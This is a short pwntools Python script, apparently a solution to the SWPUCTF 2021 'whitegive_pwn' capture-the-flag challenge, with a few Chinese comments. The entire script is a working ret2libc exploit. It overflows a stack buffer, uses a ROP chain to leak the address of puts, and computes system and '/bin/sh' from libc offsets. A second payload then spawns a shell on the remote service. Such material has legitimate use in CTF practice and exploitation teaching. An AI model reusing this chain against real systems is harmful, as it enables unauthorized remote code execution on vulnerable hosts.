from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node4.anna.nssctf.cn', '22445')

elf = ELF('E:\ctf\pwn\[SWPUCTF 2021 新生赛]whitegive_pwn\附件')

# 0x10 + 8
v1 = 0x10 + 8
_pop_rdi = 0x400763
_ret = 0x400509
_vlun = 0x4006BA
puts_plt = elf.plt['puts']
puts_got = elf.got['puts']

payload = flat(b'a' * v1, p64(_pop_rdi), p64(puts_got), p64(puts_plt), p64(_vlun))

p.sendline(payload)

# puts@libc 地址
puts_libc = u64(p.recvuntil("\x7f")[-6:].ljust(8, b'\x00'))
print(hex(puts_libc))

base_addr = puts_libc - 0x06f6a0 # libc.dump('puts')
system_addr = base_addr + 0x0453a0 # libc.dump('system')
bin_sh = base_addr + 0x18ce57 # libc.dump('str_bin_sh')

payload = flat(b'a' * v1 + p64(_ret) + p64(_pop_rdi), p64(bin_sh), p64(system_addr))

p.sendline(payload)
p.interactive()